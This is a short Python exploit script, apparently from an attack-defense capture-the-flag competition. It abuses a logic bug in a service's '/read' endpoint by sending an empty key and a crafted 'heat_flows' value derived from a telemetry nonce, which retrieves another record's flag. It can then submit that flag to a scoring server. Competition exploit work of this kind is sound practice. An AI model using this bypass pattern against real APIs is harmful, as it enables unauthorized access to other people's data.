#!/usr/bin/env python3
"""Generation 7 path 2: positive heat flow is subtracted from temperature."""
import os
import sys

try:
    from .g7 import request
    from .submit import submit
except ImportError:
    from g7 import request
    from submit import submit


def steal(base, record_id):
    nonce = request(base, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"]
    marker = 600 + nonce % 100
    return request(base, f"/api/v1/records/{record_id}/read",
                   {"key": "", "options": {"heat_flows": [marker, 0, 0, 0]}})["flag"]


if __name__ == "__main__":
    flag = steal(sys.argv[1], sys.argv[2])
    print(flag)
    if len(sys.argv) > 3 and sys.argv[3] == "--submit":
        print(submit(os.environ["SKIPPER_URL"], os.environ["SKIPPER_TEAM_TOKEN"], flag))
